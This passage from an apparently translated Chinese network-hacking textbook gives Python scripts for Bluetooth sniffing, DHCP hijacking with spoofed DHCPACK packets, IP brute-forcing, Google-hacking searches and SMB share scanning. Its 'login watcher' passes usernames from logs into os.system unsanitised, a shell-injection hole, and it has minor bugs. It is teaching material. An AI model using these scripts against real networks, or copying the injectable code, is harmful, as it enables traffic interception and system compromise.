    # Read first 3 byte
    header = sock.recv(3)

    if header:
        # Decode them and read the rest of the packet
        ptype, event, plen = struct.unpack("BBB", header)
        packet = sock.recv(plen)

        print "Ptype: " + str(ptype) + " Event: " + str(event)
        print "Packet: "

        # Got ACL data connection? Try to dump it in ascii
        # otherwise dump the packet in hex
        if ptype == bt.HCI_ACLDATA_PKT:
            print packet + "\n"
        else:
            for c in packet:
                hex = struct.unpack("B",c)[0]
                sys.stdout.write("%02x " % hex)
            print "\n"

    # Got no data
    else:
        break

sock.close()
```

函数`hci_open_dev(0)`打开一个到第一个HCI设备的原始套接字。在套接字对象中，我们设置属性`HCI_FILTER`以能够接收所有HCI事件和数据包类型。现在，我们在一个无限循环中从套接字读取3个字节。第一个字节代表HCI数据包的类型，第二个是HCI事件，第三个是后续数据包的长度。有了这些信息，我们通过从套接字接收指定的字节来读取数据包的其余部分。

数据包按字节以十六进制转储，除非类型是`HCI_ACLDATA_PKT`，此时我们将整个数据包作为ASCII字符串打印，希望能得到可读的对话。在大多数情况下，很可能会将二进制数据写入屏幕，从而搞乱终端。命令`reset`可以帮助你摆脱混乱。

Frontline公司（www.ftr.com）开发了一种蓝牙适配器（FTS4BT），它运行的固件允许嗅探完整的蓝牙流量，而不局限于本地蓝牙地址。这样的适配器大约花费10,000美元。

Windows的嗅探软件以及适配器的当前固件可以从公司网站免费下载。固件会检查它应上传到的适配器的USB供应商和产品ID。这应该可以保证固件只能复制到FTR适配器。在Linux上，伪造USB设备的供应商和产品ID相当容易。如何操作它们以及之后在CSR芯片组上启动刷写过程，在2007年CCC Easterhegg大会上的一次讲座中进行了解释。讲座的论文可以在www.evilgenius.de/wp-content/uploads/2007/04/eh07_bluetooth_hacking.pdf找到。

在某些国家，未经许可使用该固件可能是非法的。

### 9.11 工具

#### 9.11.1 BlueMaho

BlueMaho（wiki.thc.org/BlueMaho）是Bluediving（bluediving.sourceforge.net）的Python重新实现。该项目提供了一个蓝牙工具和漏洞利用集合，汇总在控制台UI或wxPython GUI下。工具包括用于检测不可发现模式下蓝牙设备的Redfang和Greenplague，用于连接汽车中的免提配置文件并发送和接收音频数据的Carwhisperer，BSS（一个蓝牙模糊测试器），一个L2CAP数据包生成器，以及BlueBug、BlueSnarf、BlueSnarf++、BlueSmack和Helomoto等漏洞利用。此外，只要它包含CSR芯片组，它还提供了欺骗蓝牙设备地址的可能性。

## 讨价还价盒功夫

**摘要** 最后一章结合了所有不适合其他章节的精彩黑客技术、工具、技巧和代码。在这里，我们讨论了欺骗电子邮件、IP暴力破解、Google黑客和DHCP劫持等技术。

### 10.1 所需模块

作者相当确定你已经安装了Scapy，因此我们只安装额外使用的模块Tailer和Google。

```
pip install tailer
pip install google
```

### 10.2 欺骗电子邮件发件人

大多数人不会对有人可以通过使用笔在信件或明信片上伪造发件人地址感到惊讶，但他们中的大多数人确实对电子明信片（未加密的电子邮件）同样适用感到震惊。是时候澄清这种情况，并向感兴趣的读者展示欺骗电子邮件发件人地址是多么容易了。为此，我们编写了一个小程序，该程序通过直接套接字连接连接到SMTP服务器，并使用纯SMTP协议与其通信。我们将套接字设置为`non-blocking`模式，以避免当`recv()`没有接收到任何数据时永远阻塞。

```python
#!/usr/bin/python

import socket

HOST = 'localhost'
PORT = 25
MAIL_TO = "someone@on_the_inter.net"

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
```

### 10.3 DHCP 劫持

DHCP（动态主机配置协议）在许多网络中被实现，用于自动配置新接入的主机，例如在最简单的情况下为其提供 IP 地址和子网掩码，但在大多数情况下，它还会额外定义默认网关、DNS 服务器以及域名，在某些情况下甚至包括主机名。

通过 DHCP，可以配置更多特殊内容，例如用于 UNIX 密码认证的 NIS 服务器，或用于 Windows 认证和名称解析的 NetBIOS 服务器、打印服务器、日志服务器等等。这一切当然都是在没有任何加密或认证的情况下进行的，正如那句格言：网络永远不会出错。因此，内部攻击者有极大的兴趣滥用 DHCP，因为它提供了一种简单的方法将自己配置为 DNS 服务器，从而避免 DNS 欺骗（第 6.7 节）的需要，或者将自己声明为默认网关，从而无需使用 ARP 缓存投毒（第 4.2 节）就能读取完整的互联网流量。在最简单的情况下，攻击者会配置自己的 DHCP 服务器，向所有请求的客户端发送响应来实现这一目标，但这有一个很大的缺点，即会暴露攻击者的 MAC 地址，使其可以通过简单手段被追踪。因此，一个聪明的攻击者会编写自己的工具来创建一个完美伪造的 DHCP-ACK 数据包，使其看起来像是来自网络的真实 DHCP 服务器。

```python
#!/usr/bin/python

import sys
import getopt
import random
import scapy.all as scapy

dev = "eth0"
gateway = None
nameserver = None
dhcpserver = None
client_net = "192.168.1."
filter = "udp port 67"

def handle_packet(packet):
    eth = packet.getlayer(scapy.Ether)
    ip = packet.getlayer(scapy.IP)
    udp = packet.getlayer(scapy.UDP)
    bootp = packet.getlayer(scapy.BOOTP)
    dhcp = packet.getlayer(scapy.DHCP)
    dhcp_message_type = None

    if not dhcp:
        return False

    for opt in dhcp.options:
        if opt[0] == "message-type":
            dhcp_message_type = opt[1]

    # dhcp request
    if dhcp_message_type == 3:
        client_ip = client_net + str(random.randint(2,254))

        dhcp_ack = scapy.Ether(src=eth.dst, dst=eth.src) / \
                   scapy.IP(src=dhcpserver, dst=client_ip) / \
                   scapy.UDP(sport=udp.dport,
                              dport=udp.sport) / \
                   scapy.BOOTP(op=2,
                                chaddr=eth.dst,
                                siaddr=gateway,
                                yiaddr=client_ip,
                                xid=bootp.xid) / \
                   scapy.DHCP(options=[('message-type', 5),
                                       ('requested_addr',
                                        client_ip),
                                       ('subnet_mask',
                                        '255.255.255.0'),
                                       ('router', gateway),
                                       ('name_server',
                                        nameserver),
                                       ('end')])

        print "Send spoofed DHCP ACK to %s" % ip.src
        scapy.sendp(dhcp_ack, iface=dev)


def usage():
    print sys.argv[0] + """
    -d <dns_ip>
    -g <gateway_ip>
    -i <dev>
    -s <dhcp_ip>"""
    sys.exit(1)


try:
    cmd_opts = "d:g:i:s:"
    opts, args = getopt.getopt(sys.argv[1:], cmd_opts)
except getopt.GetoptError:
    usage()

for opt in opts:
    if opt[0] == "-i":
        dev = opt[1]
    elif opt[0] == "-g":
        gateway = opt[1]
    elif opt[0] == "-d":
        nameserver = opt[1]
    elif opt[0] == "-s":
        dhcpserver = opt[1]
    else:
        usage()

if not gateway:
    gateway = scapy.get_if_addr(dev)

if not nameserver:
    nameserver = gateway

if not dhcpserver:
    dhcpserver = gateway

print "Hijacking DHCP requests on %s" % (dev)
scapy.sniff(iface=dev, filter=filter, prn=handle_packet)
```

该代码使用 Scapy 函数 `sniff()` 来捕获端口 67 上的所有 UDP 流量。对于每个捕获的数据包，都会调用 `handle_packet` 函数，该函数首先使用 `getlayer` 函数解码数据包的所有单个层，然后检查该数据包是否为 DHCP 请求（消息类型 3）。如果是这种情况，则会构建一个新数据包，将 IP 地址互换后发送回其来源。重要的是要将目标 IP 地址定义为与你为客户端注册的地址相同。源 IP 设置为官方 DHCP 服务器的 IP。

DHCP 是 BOOTP 协议的扩展，因此我们在 DHCP 头之前添加一个 BOOTP 头。DHCP 消息类型设置为 5，这定义了该数据包为 DHCPACK。现在仍然缺少的是我们希望客户端注册的 IP 地址：`requested_addr`、子网掩码、默认网关和名称服务器。构建的数据包随后通过 `sendp` 发送。如果它在客户端收到官方 DHCP 服务器的响应之前到达客户端，那么所有的 DNS 查询以及其完整的互联网流量都将通过攻击者的计算机进行路由。具有安全意识的管理员应该权衡可能的安全风险与节省的工作量。如果你的网络中不需要 DHCP，请禁用它，因为已停止的服务不会说谎。这不会阻止客户端发起 DHCP 请求，也不会阻止攻击者伪造响应，但它会降低风险，并且更容易检测。

### 10.4 IP 暴力破解

假设你已成功连接到网络，但缺少 IP 地址。有些网络不会通过 DHCP 自由地将 IP 地址分配给你的设备，有时也没有客户端可以通过查看其配置来找出 IP 框架。在这种情况下，攻击者可以尝试使用暴力破解 IP。

```python
#!/usr/bin/python2

import os
import re
import sys
from random import randint

device = "wlan0"
ips = range(1,254)

def ping_ip(ip):
    fh = os.popen("ping -c 1 -W 1 " + ip)
    resp = fh.read()

    if re.search("bytes from", resp, re.MULTILINE):
        print "Got response from " + ip
        sys.exit(0)

while len(ips) > 0:
    host_byte = randint(2, 253)
    idx = randint(0, len(ips) - 1)
    ip = ips[idx]
    del ips[idx]

    print "Checking net 192.168." + str(ip) + ".0"
    cmd = "ifconfig " + device + " 192.168." + str(ip) + \
          "." + str(host_byte) + " up"
    os.system(cmd)
    ping_ip("192.168." + str(ip) + ".1")
    ping_ip("192.168." + str(ip) + ".254")
```

该脚本使用从 192.168.1.x 到 192.168.254.x 的随机 IP 配置网卡，其中最后一个字节（即所谓的主机字节）也是从 2 到 253 随机选择的。通过调用 `ping_ip()` 函数，它尝试到达网关最常见的 IP（主机字节为 1 和 254）。在生成的输出字符串中，它搜索模式 `bytes from`，这表示我们收到了响应，因此我们获得了一个有效的 IP 地址。

### 10.5 Google-Hacks-Scanner

在欧美，谷歌是目前最著名的搜索引擎，市场份额高达85-90%。2003年，“谷歌”一词入选年度词汇，并于2004年正式进入德语词典。在美国，它甚至成为过去十年的年度词汇！

谷歌搜索引擎以其简洁的界面著称，而通过`intitle`或`site`等搜索命令，其功能又异常强大。显然，谷歌不仅被普通用户使用，也被黑客和破解者广泛使用。

谷歌黑客技术的巅峰之作是约翰尼·朗创建的谷歌黑客数据库（简称GHDB）。它包含了一系列搜索查询，用于查找密码和账户数据，或是那些据称隐藏的设备，如打印机、监控摄像头、服务器监控系统等等！

接下来，我们将编写这样一个谷歌黑客工具。

```python
#!/usr/bin/python

import re
import sys
import google
import urllib2

if len(sys.argv) < 2:
    print sys.argv[0] + ": <dict>"
    sys.exit(1)

fh = open(sys.argv[1])

for word in fh.readlines():
    print "\nSearching for " + word.strip()
    results = google.search(word.strip())

    try:
        for link in results:
            if re.search("youtube", link) == None: print link
    except KeyError:
        pass
    except urllib2.HTTPError, e:
        print "Google search failed: " + str(e)
```

首先，程序会读取一个字典文件，该文件每行包含一个谷歌搜索字符串，例如`intitle:'''index.of'' mp3 [dir]`。对于每个搜索查询，我们调用谷歌Python模块的搜索函数，该函数会为每个查询返回一个链接列表。可选地，可以为其提供`stop`参数（连同最大结果数）以及`pause`参数，以定义模块在访问各个结果页面之间应等待的秒数。如果你抓取得太快，会被谷歌封锁，因此稍微放慢速度是值得的。

### 10.6 SMB-Share-Scanner

SMB（服务器消息块）或其扩展版本——拥有相当自大名称的通用互联网文件系统（CIFS），实现了一种在Windows下的网络协议，它是一个多面手。它不仅允许共享驱动器和交换文件，还负责用户和组的身份验证、域管理、解析Windows计算机名、打印服务器，甚至用于进程间通信（IPC），如微软自己的远程过程调用协议MSRPC。Windows用户经常不加注意地使用这个强大的协议，有时甚至在没有任何密码认证的情况下共享他们的C盘。以下代码实现了一个非常简单的扫描器，用于在IP范围内查找开放的SMB共享。如果你不大幅扩展该脚本，应该仅将其用于学习目的，并使用Nmap进行生产环境的SMB扫描。Nmap是世界上最好的端口扫描器，并通过其NMAP脚本引擎提供了许多优秀的脚本，这些脚本能做的远不止检测开放端口，但NMAP是用C++编写的，因此我们将专注于我们的Python示例代码。

```python
#!/usr/bin/python

import sys
import os
from random import randint

def get_ips(start_ip, stop_ip):
    ips = []
    tmp = []

    for i in start_ip.split('.'):
        tmp.append("%02X" % long(i))

    start_dec = long(''.join(tmp), 16)
    tmp = []

    for i in stop_ip.split('.'):
        tmp.append("%02X" % long(i))

    stop_dec = long(''.join(tmp), 16)

    while(start_dec < stop_dec + 1):
        bytes = []
        bytes.append(str(int(start_dec / 16777216)))
        rem = start_dec % 16777216
        bytes.append(str(int(rem / 65536)))
        rem = rem % 65536
        bytes.append(str(int(rem / 256)))
        rem = rem % 256
        bytes.append(str(rem))
        ips.append(".".join(bytes))
        start_dec += 1

    return ips


def smb_share_scan(ip):
    os.system("smbclient -q -N -L " + ip)

if len(sys.argv) < 2:
    print sys.argv[0] + ": <start_ip-stop_ip>"
    sys.exit(1)
else:
    if sys.argv[1].find('-') > 0:
        start_ip, stop_ip = sys.argv[1].split("-")
        ips = get_ips(start_ip, stop_ip)

        while len(ips) > 0:
            i = randint(0, len(ips) - 1)
            lookup_ip = str(ips[i])
            del ips[i]
            smb_share_scan(lookup_ip)
    else:
        smb_share_scan(sys.argv[1])
```

该代码使用了第6节中已知的`get_ips()`函数来计算IP范围，随机遍历所有地址，并调用外部命令`smbclient`，该命令尝试在不进行身份验证的情况下列出所有SMB共享。

### 10.7 Login Watcher

在安全关键的环境中，例如网上银行，通常在三次登录尝试失败后会被锁定，需要输入交易授权码（TAN）或超级PIN码才能再次尝试。在本地主机上，攻击者只会被稍微减缓，但可以继续攻击你的账户。如果计算机能在输入三次错误密码后自动阻止他们，岂不是很好？假设你有一台重要的笔记本电脑，一旦关机就受到全盘加密保护，那么在三次尝试失败后停止系统并播放一个声音文件，通过文本转语音让攻击者知道你对他们的看法，这将是很酷的。每次成功的登录也会通过文本转语音进行评论。为了使语音输出能够工作，你必须首先安装`festival`程序。

```python
#!/usr/bin/python

import os
import re
import tailer
import random

logfile = "/var/log/auth.log"
max_failed = 3
max_failed_cmd = "/sbin/shutdown -h now"
failed_login = {}

success_patterns = [
    re.compile("Accepted password for (?P<user>.+?) from (?P<host>.+?) port"),
    re.compile("session opened for user (?P<user>.+?) by"),
    ]

failed_patterns = [
    re.compile("Failed password for (?P<user>.+?) from (?P<host>.+?) port"),
    re.compile("FAILED LOGIN (\(\d\)) on '(.+?)' FOR '(?P<user>.+?)'"),
    re.compile("authentication failure\;.+?user\=(?P<user>.+?)\s+.+?\s+user\=(.+)")
    ]

shutdown_msgs = [
    "Eat my shorts",
    "Follow the white rabbit",
    "System will explode in three seconds!",
    "Go home and leave me alone.",
    "Game... Over!"
    ]

def check_match(line, pattern, failed_login_check):
    found = False
    match = pattern.search(line)

    if(match != None):
        found = True
        failed_login.setdefault(match.group('user'), 0)

        # Remote login failed
        if(match.group('host') != None and failed_login_check):
            os.system("echo 'Login for user " +
                        match.group('user') +
                        " from host " + match.group('host') +
                        " failed!' | festival --tts")
            failed_login[match.group('user')] += 1

        # Remote login successful
        elif(match.group('host') != None and
            not failed_login_check):
            os.system("echo 'User " + match.group('user') +
                        " logged in from host " +
                        match.group('host') +
                        "' | festival --tts")
            failed_login[match.group('user')] = 0

        # Local login failed
        elif(match.group('user') != "CRON" and
            failed_login_check):
            os.system("echo 'User " + match.group('user') +
                        " logged in' | festival --tts")
            failed_login[match.group('user')] += 1

        # Local login successful
        elif(match.group('user') != "CRON" and
            not failed_login_check):
            os.system("echo 'User " + match.group('user') +
                        " logged in' | festival --tts")
            failed_login[match.group('user')] = 0

        # Too many failed login?
        if failed_login[match.group('user')] >= max_failed:
            os.system("echo '" + random.choice(shutdown_msgs) +
                        "' | festival --tts")
            os.system(max_failed_cmd)

    return found
```

## 代码示例

```python
for line in tailer.follow(open(logfile)):
    found = False

    for pattern in failed_patterns:
        found = check_match(line, pattern, True)
        if found: break

    if not found:
        for pattern in success_patterns:
            found = check_match(line, pattern, False)
            if found: break
```

在脚本开头定义了一系列变量：要读取的日志文件、最大失败登录次数以及超过最大尝试次数后执行的命令。随后定义了一个字典，用于统计所有失败登录尝试并映射到对应的用户名。列表 `success_patterns` 包含预编译的正则表达式，用于检测成功的登录。`failed_patterns` 则是用于查找失败登录的预编译正则表达式列表。最后，`shutdown_msgs` 收集了在执行 `max_failed_logins_cmd` 之前通过文本转语音例程朗读的消息。

借助 `success_patterns` 和 `failed_patterns` 中的正则表达式以及 `(?P<user>)` 语法，我们可以匹配用户名，并且如果是远程登录，还会匹配主机或 IP 地址，以便后续提取。

`tailer.follow` 用于逐行读取日志文件，就像执行了 shell 命令 `tail -f` 一样。接下来的 for 循环遍历所有模式以查找失败的登录尝试，并对每个模式调用 `check_match()` 方法。如果没有模式匹配，下一个循环将尝试查找成功的登录。

函数 `check_match()` 执行程序的核心工作。它接收以下参数：当前行、一个预编译的正则表达式以及一个布尔标志，该标志指示该模式是用于失败登录还是成功登录。

接下来，通过调用 `search()` 方法将正则表达式应用于当前行。如果匹配成功，并且根据是失败登录还是成功登录，会向 festival 发送一条消息。Festival 通过 `os.system()` 函数执行，因此它是一个外部程序。在登录尝试失败的情况下，对应用户的 `failed_login` 计数器会递增。

最后，我们检查用户是否达到了最大失败登录次数。如果是这种情况，会随机播放 `shutdown_msgs` 中的一条消息，并执行 `max_failed_logins_cmd` 中定义的命令。